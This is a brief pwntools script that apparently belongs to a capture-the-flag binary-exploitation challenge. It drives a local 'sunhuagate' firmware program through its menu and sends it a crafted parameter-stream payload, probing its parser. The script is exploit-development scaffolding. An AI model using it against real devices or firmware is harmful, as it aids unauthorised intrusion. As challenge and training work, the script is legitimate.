from pwn import *

context.log_level = 'debug'
p = process('/home/kaizo/kapersky/pwn/sunhua/static/firmware/sunhuagate')

def menu(opt):
    p.recvuntil(b">> ")
    p.sendline(opt)

# 1. Add GGDT Device
menu(b"3")
p.recvuntil(b": ")
p.sendline(b"SHCGGDT0000001")

# 2. Show Devices
menu(b"1")
p.recvuntil(b" * SHCGGDT0000001")

# 3. Batch Param Stream update (Option 6)
stream_payload = b"14:SHCGGDT0000001d2:tsi1700000000q2:cti1q4:tcidi3q2:sti2q"
menu(b"6")
p.recvuntil(b": ")
p.sendline(stream_payload)

# 4. Show Device State
menu(b"2")
p.recvuntil(b": ")
p.sendline(b"SHCGGDT0000001")

p.close()
